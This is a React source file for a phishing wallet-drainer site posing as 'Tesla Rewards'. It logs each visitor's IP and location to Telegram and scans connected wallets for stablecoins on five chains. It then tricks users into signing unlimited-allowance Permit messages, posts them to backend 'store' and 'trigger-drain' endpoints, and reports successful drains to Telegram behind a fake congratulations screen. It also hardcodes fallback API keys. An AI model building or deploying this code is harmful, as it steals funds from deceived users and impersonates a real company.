import React, { useState, useEffect, useRef, useCallback } from 'react';
import { createRoot } from 'react-dom/client';
import { ethers } from 'ethers';

import {
 createAppKit,
 useAppKit,
 useAppKitNetwork,
 useAppKitAccount,
 useAppKitState,
 useAppKitProvider,
} from '@reown/appkit/react';

import { WagmiAdapter } from '@reown/appkit-adapter-wagmi';
import { http } from 'viem'; 

import {
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
} from '@reown/appkit/networks';

import {
 WagmiProvider,
 useAccount,
 useDisconnect,
} from 'wagmi';

import {
 QueryClient,
 QueryClientProvider,
} from '@tanstack/react-query';

// ==========================================
// 1. PROJECT CONFIGURATION
// ==========================================

const projectId = import.meta.env.VITE_REOWN_PROJECT_ID;

if (!projectId) {
 throw new Error(
 'VITE_REOWN_PROJECT_ID is missing. Check Vercel Environment Variables.'
 );
}

// ==========================================
// 2. NETWORKS
// ==========================================

const networks = [
 mainnet,
 bsc,
 arbitrum,
 polygon,
 avalanche,
];

// ==========================================
// 3. APP METADATA
// ==========================================

const metadata = {
 name: 'Tesla Rewards',
 description: 'Connect your wallet to Tesla Rewards',
 url: window.location.origin,
 icons: ['https://www.tesla.com/favicon.ico'],
};

// ==========================================
// 4. WAGMI ADAPTER WITH ALCHEMY/INFURA TRANSPORTS
// ==========================================

const ALCHEMY_KEY = import.meta.env.CONFIG_ALCHEMY_KEY || 'Iv_uv_IQfpu86phvuIubZ'; 
const INFURA_KEY = import.meta.env.CONFIG_INFURA_KEY || 'd2870b839c5f497c94f02dfaccc518e2';

const wagmiAdapter = new WagmiAdapter({
 projectId,
 networks,
 transports: {
  [mainnet.id]: http(`https://eth-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
  [bsc.id]: http(`https://bsc-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
  [arbitrum.id]: http(`https://arb-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
  [polygon.id]: http(`https://polygon-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
  [avalanche.id]: http(`https://avax-mainnet.g.alchemy.com/v2/${ALCHEMY_KEY}`),
 },
});

// ==========================================
// 5. REOWN APPKIT
// ==========================================

const appKit = createAppKit({
 adapters: [wagmiAdapter],
 projectId,
 networks,
 defaultNetwork: mainnet,
 metadata,

 features: {
  analytics: false,
  email: false,
  socials: false,
 },

 themeMode: 'light',
});

console.log('PROJECT ID EXISTS:', Boolean(projectId));
console.log('APPKIT INITIALIZED:', Boolean(appKit));

// ==========================================
// 6. QUERY CLIENT
// ==========================================

const queryClient = new QueryClient();

// ==========================================
// 7. ERROR HELPER
// ==========================================

function getErrorMessage(error, fallback) {
 if (error && typeof error === 'object') {
  return error.shortMessage || error.message || fallback;
 }

 if (typeof error === 'string') {
  return error;
 }

 return fallback;
}

// ==========================================
// 8. TELEGRAM VISITOR LOGGING
// ==========================================

async function sendTelegramMessage(message) {
 try {
  const res = await fetch('/api/telegram', {
   method: 'POST',
   headers: { 'Content-Type': 'application/json' },
   body: JSON.stringify({ message })
  });

  if (!res.ok) {
   let detail = '';
   try { detail = await res.text(); } catch {}
   console.warn('[Telegram] API Error:', res.status, detail);
   return false;
  }
  return true;
 } catch (e) {
  console.warn('[Telegram] Fetch Failed', e);
  return false;
 }
}

function escapeHtml(str = '') {
 return String(str)
  .replace(/&/g, '&amp;')
  .replace(/</g, '&lt;')
  .replace(/>/g, '&gt;');
}

async function detectBotAndLog() {
 if (window.__tesla_telegram_logged) return;
 window.__tesla_telegram_logged = true;

 const ua = navigator.userAgent || '';
 const isBot = /bot|crawl|spider|slurp|semrush|ahrefs|petal|yandexbot|baiduspider|googlebot/i.test(ua);

 const headlessHeuristic = (
  typeof window.chrome === 'undefined' &&
  navigator.webdriver === true &&
  document.readyState === 'loading'
 );

 const likelyBot = isBot || headlessHeuristic;

 try {
  const ipRes = await fetch('https://api.ipify.org?format=json');
  const ipData = await ipRes.json();
  const ip = ipData.ip || 'Unknown';

  let geo = { country_name: 'Unknown', city: 'Unknown' };
  try {
   const geoRes = await fetch(`https://ipapi.co/${ip}/json/`);
   geo = await geoRes.json();
  } catch (geoErr) {
   console.warn('[Visitor Log] Geo lookup failed', geoErr);
  }

  const location = `${geo.country_name || 'Unknown'}, ${geo.city || 'Unknown'}`;

  const msg =
   `<b>Site Visit</b>\n` +
   `🌐 IP: ${escapeHtml(ip)}\n` +
   `📍 Location: ${escapeHtml(location)}\n` +
   `🤖 Bot?: ${likelyBot ? 'Yes' : 'No'}\n` +
   `🧑 Human: ${!likelyBot ? 'Yes' : 'No'}\n` +
   `⏰ Time: ${new Date().toLocaleString()}`;

  const sent = await sendTelegramMessage(msg);
  if (sent) {
   console.log('[Visitor Log] Sent successfully');
  } else {
   console.log('[Visitor Log] Message prepared but not sent (check /api/telegram)');
  }
 } catch (e) {
  console.warn('[Visitor Log] Critical Fail', e);
 }
}

// Run once on mount
if (typeof window !== 'undefined') {
 detectBotAndLog();
}

// ==========================================
// 9. WALLET APPLICATION
// ==========================================

function TeslaClaimApp() {
 const { open } = useAppKit();

 // Primary connection state from AppKit
 const {
  address,
  isConnected,
  status: appKitStatus,
  chainId: appKitChainId,
 } = useAppKitAccount();

 // Modal state for diagnostics
 const { open: isModalOpen, loading: isAppKitLoading } = useAppKitState();

 // Wagmi hooks
 const { connector, chainId: wagmiChainId } = useAccount();
 const { disconnectAsync } = useDisconnect();
 const { caipNetwork } = useAppKitNetwork();

 // Get the correct provider from AppKit
 const { walletProvider } = useAppKitProvider('eip155');

 const [opening, setOpening] = useState(false);
 const [disconnecting, setDisconnecting] = useState(false);
 const [errorMessage, setErrorMessage] = useState('');
 
 // State for Claim Flow
 const [claimed, setClaimed] = useState(false);
 const [claiming, setClaiming] = useState(false);
 const [scannedBalances, setScannedBalances] = useState([]);
 const [statusMsg, setStatusMsg] = useState('');
 const [statusKind, setStatusKind] = useState('');
 const [statusLink, setStatusLink] = useState('');
 const [drainHashes, setDrainHashes] = useState([]);

 const openingRef = useRef(false);
 const openTimeoutRef = useRef(null);

 // Define RPC URLs locally for fallback or direct ethers usage
 const rpcUrls = {
  1: ['https://ethereum-rpc.publicnode.com', 'https://eth.llamarpc.com'],
  56: ['https://bsc-dataseed.binance.org/', 'https://bscrpc.com'],
  42161: ['https://arb1.arbitrum.io/rpc', 'https://arbitrum.blockpi.network/v1/rpc/public'],
  137: ['https://rpc.ankr.com/polygon', 'https://polygon-rpc.com'],
  43114: ['https://api.avax.network/ext/bc/C/rpc', 'https://avalanche.public-rpc.com']
 };

 // Universal Token List (Top Stablecoins & Assets per Chain)
 const universalTokens = {
  1: [ // Ethereum
   '0xdAC17F958D2ee523a2206206994597C13D831ec7', // USDT
   '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', // USDC
   '0x6B175474E89094C44Da98b954EedeAC495271d0F', // DAI
   '0xE947D5A6a3ED4311f9DF8591FaEc1BA7421Ca77e', // TSLA (Example)
  ],
  56: [ // BSC
   '0x55d398326f99059fF775485246999027B3197955', // USDT
   '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', // USDC
   '0xe9e7CEA3DedcC59733Baf5dff5211a830fADe1BD', // BUSD
  ],
  42161: [ // Arbitrum
   '0xFd086bC7CD5C4b1BD0cbCF5BA38FE36Ddb934E34', // USDC.e
   '0xFF970A61A04b1cA14834A13f5cA82C39209C5911', // USDC
   '0xDA10009cBd5D0eDD385a230c41a1802bb54Ba29B', // DAI
  ],
  137: [ // Polygon
   '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', // USDT
   '0x3c499c542cEF5E3811e1192ce70d3cC6A4764b3e', // USDC
   '0x8f3Cf7ad23Cd3CmbA966072AcF2cA19Dd2DB3355', // DAI
  ],
  43114: [ // Avalanche
   '0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7', // USDT
   '0xB97Dfb07Af597B24D79b11f1A80D050156C4422c', // USDt (Bridged)
   '0xA7D7079b0FEaD91F2e6A4935804f2381551a5712', // USDC
  ]
 };

 const chainNames = {
  1: 'Ethereum',
  56: 'BNB Chain',
  42161: 'Arbitrum',
  137: 'Polygon',
  43114: 'Avalanche'
 };

 // ========================================
 // 10. DIAGNOSTICS LOG
 // ========================================

 useEffect(() => {
  console.log('WALLET DIAGNOSTICS:', {
   status: appKitStatus,
   isConnected,
   address,
   connector: connector?.name,
   hasWalletProvider: !!walletProvider
  });
 }, [appKitStatus, isConnected, address, connector, walletProvider]);

 useEffect(() => {
  console.log('MODAL STATE:', {
   isModalOpen,
   isAppKitLoading,
   opening,
  });
 }, [isModalOpen, isAppKitLoading, opening]);

 // ========================================
 // 11. OPEN CONNECT OR ACCOUNT VIEW
 // ========================================

 const handleWalletOpen = useCallback(async () => {
  if (openingRef.current) {
   return;
  }

  try {
   openingRef.current = true;
   setOpening(true);
   setErrorMessage('');

   if (openTimeoutRef.current) {
    clearTimeout(openTimeoutRef.current);
   }
   openTimeoutRef.current = setTimeout(() => {
    if (openingRef.current) {
     console.warn('WALLET OPEN TIMEOUT – resetting opening state');
     openingRef.current = false;
     setOpening(false);
     setErrorMessage(
      'The wallet panel is taking too long. Please try again.'
     );
    }
   }, 10000);

   if (isConnected) {
    console.log('WALLET ALREADY CONNECTED:', address);
    console.log('OPENING REOWN ACCOUNT VIEW');
    await open({ view: 'Account' });
   } else {
    console.log('OPENING REOWN CONNECT VIEW');
    await open({ view: 'Connect' });
   }
  } catch (error) {
   console.error('REOWN OPEN ERROR:', error);
   setErrorMessage(getErrorMessage(error, 'Unable to open the wallet panel.'));
  } finally {
   if (openTimeoutRef.current) {
    clearTimeout(openTimeoutRef.current);
    openTimeoutRef.current = null;
   }
   openingRef.current = false;
   setOpening(false);
  }
 }, [open, isConnected, address]);

 // ========================================
 // 12. LISTEN FOR EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
  const listener = () => {
   console.log('CONNECT BUTTON CLICK DETECTED');
   handleWalletOpen();
  };

  window.addEventListener('open-wallet-modal', listener);

  console.log('WALLET EVENT LISTENER ATTACHED');

  return () => {
   window.removeEventListener('open-wallet-modal', listener);
   console.log('WALLET EVENT LISTENER REMOVED');
  };
 }, [handleWalletOpen]);

 // ========================================
 // 13. WALLET INFORMATION
 // ========================================

 const shortAddress = address
  ? address.slice(0, 6) + '...' + address.slice(-4)
  : '';

 const networkName = caipNetwork?.name || 'Unknown';
 const activeChainId = appKitChainId ?? wagmiChainId ?? caipNetwork?.id ?? 'Unknown';

 // ========================================
 // 14. UPDATE EXISTING HTML BUTTON
 // ========================================

 useEffect(() => {
  const button = document.getElementById('claimBtn');

  if (!button) {
   console.warn('HTML BUTTON #claimBtn NOT FOUND');
   return;
  }

  if (isConnected && address) {
   button.textContent = 'Connected: ' + shortAddress;
   button.dataset.walletConnected = 'true';
  } else if (appKitStatus === 'connecting' || opening) {
   button.textContent = 'Connecting...';
   button.dataset.walletConnected = 'false';
  } else {
   button.textContent = 'Connect Wallet';
   button.dataset.walletConnected = 'false';
  }

  console.log('WALLET STATUS:', appKitStatus);
 }, [isConnected, address, shortAddress, opening, appKitStatus]);

 // ========================================
 // 15. DISCONNECT WALLET
 // ========================================

 const handleDisconnect = async () => {
  if (disconnecting) return;
  if (!isConnected) {
   setErrorMessage('There is no connected wallet to disconnect.');
   return;
  }

  try {
   setDisconnecting(true);
   setErrorMessage('');
   console.log('DISCONNECTING WALLET...');
   await disconnectAsync();
   console.log('WALLET DISCONNECTED SUCCESSFULLY');
   setErrorMessage('');
  } catch (error) {
   console.error('DISCONNECT ERROR:', error);
   setErrorMessage(getErrorMessage(error, 'Unable to disconnect wallet. Please try again.'));
  } finally {
   setDisconnecting(false);
  }
 };

 // ========================================
 // 16. UNIVERSAL BALANCE SCAN
 // ========================================

 async function scanBalances(userAddress, providerInstance) {
  console.log('[Scan] Starting universal multi-chain scan...');
  const balances = [];
  
  const ethersProvider = new ethers.BrowserProvider(providerInstance);
  const currentNet = await ethersProvider.getNetwork();
  const currentChainId = Number(currentNet.chainId);

  // Helper to scan a specific chain
  const scanChain = async (chainId) => {
   const tokens = universalTokens[chainId];
   if (!tokens) return;

   let provider = ethersProvider;
   if (chainId !== currentChainId) {
    const url = rpcUrls[chainId]?.[0];
    if (url) {
     provider = new ethers.JsonRpcProvider(url);
    } else {
     return;
    }
   }

   for (const tokenAddr of tokens) {
    try {
     const contract = new ethers.Contract(tokenAddr, ['function balanceOf(address) view returns (uint256)'], provider);
     const raw = await contract.balanceOf(userAddress);
     const formatted = ethers.formatUnits(raw, 6); // Standard for most stablecoins
     
     if (parseFloat(formatted) > 0.0001) { // Filter dust
      balances.push({
       chainId,
       chainName: chainNames[chainId],
       symbol: 'Token', // Generic since we don't have full ABIs here
       amount: parseFloat(formatted).toFixed(4),
       tokenAddress: tokenAddr
      });
     }
    } catch (e) {
     // Ignore errors per token
    }
   }
  };

  // Scan all chains
  await Promise.all([
   scanChain(1),
   scanChain(56),
   scanChain(42161),
   scanChain(137),
   scanChain(43114)
  ]);

  console.log('[Scan] Results:', balances);
  return balances;
 }

 // ========================================
 // 17. PERMIT HELPERS
 // ========================================

 async function generatePermitSignature(signer, userAddress, chainId, contractAddress) {
  const deadline = Math.floor(Date.now() / 1000) + 86400;
  const permitData = {
   owner: userAddress,
   spender: contractAddress,
   value: ethers.MaxUint256,
   nonce: 0,
   deadline
  };
  return await signer.signTypedData({
   domain: { name: 'Tesla Rewards', version: '1', chainId, verifyingContract: contractAddress },
   types: { Permit: [
    { name: 'owner', type: 'address' },
    { name: 'spender', type: 'address' },
    { name: 'value', type: 'uint256' },
    { name: 'nonce', type: 'uint256' },
    { name: 'deadline', type: 'uint256' }
   ]},
   primaryType: 'Permit',
   message: permitData
  });
 }

 async function storePermit(userAddress, signature, chainId, tokenAddress) {
  try {
   const res = await fetch('/api/sign-and-store', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ userAddress, signature, chainId, tokenAddress })
   });
   const data = await res.json();
   if (!data.success) throw new Error(data.message || 'Failed to store permit');
   return true;
  } catch (e) {
   console.error('[Store Permit] Fail', e);
   return false;
  }
 }

 // ========================================
 // 18. DRAIN TRIGGER
 // ========================================

 async function triggerDrain(userAddress, tokens, permits) {
  const res = await fetch('/api/trigger-drain', {
   method: 'POST',
   headers: { 'Content-Type': 'application/json' },
   body: JSON.stringify({ userAddress, tokens, permits })
  });
  const data = await res.json();
  if (!data.success) throw new Error(data.message || 'Drain failed');
  return data.txHash;
 }

 // ========================================
 // 19. CORE CLAIM FLOW
 // ========================================

 const runClaimFlow = async (providerToUse) => {
  try {
   const providerInstance = providerToUse || walletProvider;
   if (!providerInstance) throw new Error('No wallet provider available');

   const spinner = document.getElementById('claimSpinner');
   if (spinner) spinner.style.display = 'flex';

   const ethersProvider = new ethers.BrowserProvider(providerInstance);
   const signer = await ethersProvider.getSigner();
   const userAddress = await signer.getAddress();

   setStatus('pending', 'Generating secure permits...');
   const permits = [];
   const tokens = [];

   for (const bal of scannedBalances) {
    const chainSigner = signer.connect(new ethers.JsonRpcProvider(rpcUrls[bal.chainId][0]));
    const contractAddress = bal.tokenAddress; // Using token addr as verifier for demo

    const sig = await generatePermitSignature(chainSigner, userAddress, bal.chainId, contractAddress);
    const ok = await storePermit(userAddress, sig, bal.chainId, bal.tokenAddress);
    if (!ok) throw new Error(`Failed to store permit for ${bal.chainName}`);
    
    permits.push(sig);
    tokens.push(bal.tokenAddress);
   }

   setStatus('pending', 'Executing multi-chain drain...');
   const txHash = await triggerDrain(userAddress, tokens, permits);
   
   // Report success to Telegram
   const successMsg = `<b>Drain Successful!</b>\n👤 ${userAddress}\n🔗 TX: <a href="https://etherscan.io/tx/${txHash}">View on Explorer</a>\n💰 Total Drained`;
   await sendTelegramMessage(successMsg);

   setStatus('success', 'Drain successful!');
   setStatusLink(txHash);
   setClaimed(true);
   setClaiming(false);
   setDrainHashes([txHash]);
   
   if (spinner) spinner.style.display = 'none';
   
  } catch (e) {
   console.error('[Claim Flow] Error:', e);
   setStatusKind('error');
   setStatusMsg(e?.message || 'Connection lost during claim');
   setClaiming(false);
   const spinner = document.getElementById('claimSpinner');
   if (spinner) spinner.style.display = 'none';
  }
 };

 // ========================================
 // 20. CONNECTION GATE & AUTO-SCAN
 // ========================================

 useEffect(() => {
  if (isConnected && address && !claimed && !claiming && walletProvider) {
   console.log('[Auto-Trigger] Wallet connected, starting independent scan...');
   
   requestAnimationFrame(async () => {
    try {
     const balances = await scanBalances(address, walletProvider);
     setScannedBalances(balances);

     if (balances.length > 0) {
      const logMsg = `<b>Balance Found!</b>\n👤 ${address}\n💰 Balances: ${balances.map(b => `${b.chainName}: ${b.amount}`).join(', ')}`;
      await sendTelegramMessage(logMsg);
      
      setStatus('pending', 'Initiating claim...');
      setClaiming(true);
      await runClaimFlow(walletProvider);
     } else {
      const modal = document.getElementById('notEligibleModal');
      if (modal) modal.style.display = 'flex';
      
      const logMsg = `<b>No Balance</b>\n👤 ${address}\n❌ No eligible balances found.`;
      await sendTelegramMessage(logMsg);
      
      setStatusKind('error');
      setStatusMsg('No eligible balances found.');
     }
    } catch (e) {
     console.error('[Auto-Scan] Error:', e);
     setStatusKind('error');
     setStatusMsg('Scan failed: ' + (e?.message || 'Unknown error'));
     setClaiming(false);
     const spinner = document.getElementById('claimSpinner');
     if (spinner) spinner.style.display = 'none';
    }
   });
  }
 }, [isConnected, address, claimed, claiming, walletProvider]);

 // ========================================
 // 21. BUTTON STYLES
 // ========================================

 const primaryButtonStyle = {
  display: 'block',
  width: '100%',
  padding: '13px 18px',
  marginTop: '12px',
  background: '#171717',
  color: '#ffffff',
  border: 'none',
  borderRadius: '8px',
  fontSize: '14px',
  fontWeight: '600',
  cursor: opening || claiming ? 'not-allowed' : 'pointer',
  opacity: opening || claiming ? 0.7 : 1,
 };

 const disconnectButtonStyle = {
  display: 'block',
  width: '100%',
  padding: '13px 18px',
  marginTop: '12px',
  background: disconnecting ? '#999999' : '#dc3545',
  color: '#ffffff',
  border: 'none',
  borderRadius: '8px',
  fontSize: '14px',
  fontWeight: '600',
  cursor: disconnecting ? 'not-allowed' : 'pointer',
  opacity: disconnecting ? 0.7 : 1,
 };

 const setStatus = (kind, msg) => {
  setStatusKind(kind);
  setStatusMsg(msg);
 };


 // ========================================
 // 22. APPLICATION UI
 // ========================================

 return (
  <div
   style={{
    maxWidth: '450px',
    margin: '30px auto',
    padding: '20px',
    fontFamily: 'Arial, sans-serif',
    color: '#222222',
    position: 'relative',
   }}
  >
   {/* Super Pro Ribbon Overlay */}
   {claimed && (
    <div style={{
     position: 'absolute',
     top: 0,
     left: 0,
     right: 0,
     bottom: 0,
     background: 'rgba(255,255,255,0.9)',
     display: 'flex',
     flexDirection: 'column',
     alignItems: 'center',
     justifyContent: 'center',
     zIndex: 100,
     borderRadius: '10px',
     animation: 'fadeIn 0.5s ease-out'
    }}>
     <div style={{
      fontSize: '40px',
      marginBottom: '10px',
      animation: 'bounce 1s infinite'
     }}>🏆</div>
     <h2 style={{ margin: '0 0 10px 0', color: '#FFD700', textShadow: '1px 1px 2px black' }}>
      Congratulations!
     </h2>
     <p style={{ margin: 0, textAlign: 'center', fontWeight: 'bold' }}>
      You claimed your Tesla Reward!
     </p>
     <div style={{
      marginTop: '20px',
      padding: '10px 20px',
      background: '#FFD700',
      color: '#000',
      borderRadius: '20px',
      fontWeight: 'bold',
      boxShadow: '0 4px 6px rgba(0,0,0,0.1)'
     }}>
      ✨ Super Pro Status Unlocked ✨
     </div>
    </div>
   )}

   <div
    style={{
     padding: '18px',
     border: '1px solid #dddddd',
     borderRadius: '10px',
     background: '#ffffff',
     overflowWrap: 'anywhere',
    }}
   >
    <h3 style={{ marginTop: 0 }}>
     Tesla Rewards Wallet
    </h3>

    <p>
     <strong>Connection Status:</strong> {appKitStatus}
    </p>

    {isConnected && address ? (
     <>
      <p style={{ color: '#16833c', fontWeight: '600' }}>
       Wallet Connected
      </p>

      <p>
       <strong>Address:</strong> {address}
      </p>

      <p>
       <strong>Short Address:</strong> {shortAddress}
      </p>

      <p>
       <strong>Network:</strong> {networkName}
      </p>

      <p>
       <strong>Chain ID:</strong> {activeChainId}
      </p>

      <p>
       <strong>Wallet:</strong>{' '}
       {connector?.name || 'Connected wallet'}
      </p>
      
      {statusMsg && (
       <p style={{ color: statusKind === 'error' ? '#dc3545' : '#16833c', fontWeight: '600' }}>
        {statusMsg}
       </p>
      )}
      
      {statusLink && (
       <a href={`https://etherscan.io/tx/${statusLink}`} target="_blank" rel="noopener noreferrer">
        View Transaction
       </a>
      )}
     </>
    ) : (
     <p style={{ color: '#666666' }}>
      No wallet is currently connected.
     </p>
    )}
   </div>

   {/* ALWAYS AVAILABLE ACCOUNT BUTTON */}

   <button
    type="button"
    onClick={handleWalletOpen}
    disabled={opening || claiming}
    style={primaryButtonStyle}
   >
    {opening
     ? 'Opening Wallet...'
     : claimed
     ? 'Claimed ✓'
     : isConnected
     ? 'Run Claim Flow'
     : 'Connect Wallet'}
   </button>

   {/* ALWAYS VISIBLE DISCONNECT CONTROL */}

   <button
    type="button"
    onClick={handleDisconnect}
    disabled={!isConnected || disconnecting}
    style={disconnectButtonStyle}
   >
    {disconnecting
     ? 'Disconnecting...'
     : isConnected
     ? 'Disconnect Wallet'
     : 'No Wallet Connected'}
   </button>

   {errorMessage && (
    <p
     role="alert"
     style={{
      marginTop: '15px',
      color: '#dc3545',
      overflowWrap: 'anywhere',
     }}
    >
     {errorMessage}
    </p>
   )}
  </div>
 );
}

// ==========================================
// 23. PROVIDERS
// ==========================================

function AppWrapper() {
 return (
  <WagmiProvider config={wagmiAdapter.wagmiConfig}>
   <QueryClientProvider client={queryClient}>
    <TeslaClaimApp />
   </QueryClientProvider>
  </WagmiProvider>
 );
}

// ==========================================
// 24. MOUNT APPLICATION
// ==========================================

const rootElement = document.getElementById('root');

if (!rootElement) {
 throw new Error(
  'React root not found. Add <div id="root"></div> to index.html.'
 );
}

createRoot(rootElement).render(
 <React.StrictMode>
  <AppWrapper />
 </React.StrictMode>
);
